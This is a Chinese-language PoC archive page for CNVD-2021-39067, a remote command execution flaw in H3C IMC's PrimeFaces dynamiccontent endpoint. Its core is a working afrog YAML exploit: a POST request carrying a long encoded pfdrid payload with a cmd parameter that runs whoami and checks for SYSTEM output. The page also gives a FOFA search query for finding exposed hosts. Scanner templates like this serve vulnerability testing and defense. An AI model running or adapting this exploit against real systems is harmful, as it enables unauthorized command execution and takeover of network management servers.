---
title: 'CNVD-2021-39067: H3C IMC dynamiccontent.properties.xhtm 远程命令执行'
cve: ''
severity: 高危
type: ''
vendor: ''
product: H3C IMC
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/CNVD/2021/CNVD-2021-39067.yaml
biupoc_url: https://poc.biu.life/ti/dmUgrgcYazCqv60iQyG-Kmu74gj-wN_OU0Fp6ZNy5YCYovPYkOEuGB5T-_YyDKuVlRxnGcmEAAAZtbPU1DMOZAz26l85feStXf5UfZCuxBwzS9_M8c9CNVZ65o0XVkFGwVu2fWo
references:
- https://peiqi.wgpsec.org/wiki/webapp/H3C/H3C%20IMC%20dynamiccontent.properties.xhtm%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C.html
- https://www.saury.net/poc-navigation
- https://zhiliao.h3c.com/theme/exportCaseWord?caseId=220560
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
- https://avd.aliyun.com/nonvd/list?page=189
- https://www.saury.net/author/3/page/24?tab=post&status=moderator&orderby=date
- https://github.com/Kento-Sec/poc
- https://www.ddosi.org/afrog/
---

# CNVD-2021-39067: H3C IMC dynamiccontent.properties.xhtm 远程命令执行

> 数据来源：[BiuPoC](https://poc.biu.life/ti/dmUgrgcYazCqv60iQyG-Kmu74gj-wN_OU0Fp6ZNy5YCYovPYkOEuGB5T-_YyDKuVlRxnGcmEAAAZtbPU1DMOZAz26l85feStXf5UfZCuxBwzS9_M8c9CNVZ65o0XVkFGwVu2fWo) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：H3C IMC
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

H3C IMC dynamiccontent.properties.xhtm 存在远程命令执行，攻击者通过构造特殊的请求造成远程命令执行fofa: "/imc/login.jsf" && body="/imc/javax.faces.resource/images/login_help.png.jsf?ln=primefaces-imc-new-webui"

## PoC

```yaml
id: CNVD-2021-39067

info:
  name: H3C IMC dynamiccontent.properties.xhtm 远程命令执行
  author: zan8in
  severity: high
  description: |-
    H3C IMC dynamiccontent.properties.xhtm 存在远程命令执行，攻击者通过构造特殊的请求造成远程命令执行
    fofa: "/imc/login.jsf" && body="/imc/javax.faces.resource/images/login_help.png.jsf?ln=primefaces-imc-new-webui"
  reference:
    - https://www.cnvd.org.cn/patchInfo/show/270651
  tags: cnvd,cnvd2021,rce
  created: 2021/10/23

rules:
  r0:
    request:
      method: POST
      path: /imc/javax.faces.resource/dynamiccontent.properties.xhtml
      body: |
        pfdrt=sc&ln=primefaces&pfdrid=uMKljPgnOTVxmOB%2BH6%2FQEPW9ghJMGL3PRdkfmbiiPkUDzOAoSQnmBt4dYyjvjGhVqupdmBV%2FKAe9gtw54DSQCl72JjEAsHTRvxAuJC%2B%2FIFzB8dhqyGafOLqDOqc4QwUqLOJ5KuwGRarsPnIcJJwQQ7fEGzDwgaD0Njf%2FcNrT5NsETV8ToCfDLgkzjKVoz1ghGlbYnrjgqWarDvBnuv%2BEo5hxA5sgRQcWsFs1aN0zI9h8ecWvxGVmreIAuWduuetMakDq7ccNwStDSn2W6c%2BGvDYH7pKUiyBaGv9gshhhVGunrKvtJmJf04rVOy%2BZLezLj6vK%2BpVFyKR7s8xN5Ol1tz%2FG0VTJWYtaIwJ8rcWJLtVeLnXMlEcKBqd4yAtVfQNLA5AYtNBHneYyGZKAGivVYteZzG1IiJBtuZjHlE3kaH2N2XDLcOJKfyM%2FcwqYIl9PUvfC2Xh63Wh4yCFKJZGA2W0bnzXs8jdjMQoiKZnZiqRyDqkr5PwWqW16%2FI7eog15OBl4Kco%2FVjHHu8Mzg5DOvNevzs7hejq6rdj4T4AEDVrPMQS0HaIH%2BN7wC8zMZWsCJkXkY8GDcnOjhiwhQEL0l68qrO%2BEb%2F60MLarNPqOIBhF3RWB25h3q3vyESuWGkcTjJLlYOxHVJh3VhCou7OICpx3NcTTdwaRLlw7sMIUbF%2FciVuZGssKeVT%2FgR3nyoGuEg3WdOdM5tLfIthl1ruwVeQ7FoUcFU6RhZd0TO88HRsYXfaaRyC5HiSzRNn2DpnyzBIaZ8GDmz8AtbXt57uuUPRgyhdbZjIJx%2FqFUj%2BDikXHLvbUMrMlNAqSFJpqoy%2FQywVdBmlVdx%2BvJelZEK%2BBwNF9J4p%2F1fQ8wJZL2LB9SnqxAKr5kdCs0H%2FvouGHAXJZ%2BJzx5gcCw5h6%2Fp3ZkZMnMhkPMGWYIhFyWSSQwm6zmSZh1vRKfGRYd36aiRKgf3AynLVfTvxqPzqFh8BJUZ5Mh3V9R6D%2FukinKlX99zSUlQaueU22fj2jCgzvbpYwBUpD6a6tEoModbqMSIr0r7kYpE3tWAaF0ww4INtv2zUoQCRKo5BqCZFyaXrLnj7oA6RGm7ziH6xlFrOxtRd%2BLylDFB3dcYIgZtZoaSMAV3pyNoOzHy%2B1UtHe1nL97jJUCjUEbIOUPn70hyab29iHYAf3%2B9h0aurkyJVR28jIQlF4nT0nZqpixP%2Fnc0zrGppyu8dFzMqSqhRJgIkRrETErXPQ9sl%2BzoSf6CNta5ssizanfqqCmbwcvJkAlnPCP5OJhVes7lKCMlGH%2BOwPjT2xMuT6zaTMu3UMXeTd7U8yImpSbwTLhqcbaygXt8hhGSn5Qr7UQymKkAZGNKHGBbHeBIrEdjnVphcw9L2BjmaE%2BlsjMhGqFH6XWP5GD8FeHFtuY8bz08F4Wjt5wAeUZQOI4rSTpzgssoS1vbjJGzFukA07ahU%3D&cmd=whoami
    expression: response.status == 200 && response.body.bcontains(b'authority\\system')
expression: r0()
```

独立文件：[`pocs/2025/2025_cnvd-2021-39067-h3c-imc-dynamiccontent-properties-xhtm-远程命令执行.yaml`](../../pocs/2025/2025_cnvd-2021-39067-h3c-imc-dynamiccontent-properties-xhtm-远程命令执行.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/CNVD/2021/CNVD-2021-39067.yaml
- https://peiqi.wgpsec.org/wiki/webapp/H3C/H3C%20IMC%20dynamiccontent.properties.xhtm%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C.html
- https://www.saury.net/poc-navigation
- https://zhiliao.h3c.com/theme/exportCaseWord?caseId=220560
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
- https://avd.aliyun.com/nonvd/list?page=189
- https://www.saury.net/author/3/page/24?tab=post&status=moderator&orderby=date
- https://github.com/Kento-Sec/poc
- https://www.ddosi.org/afrog/
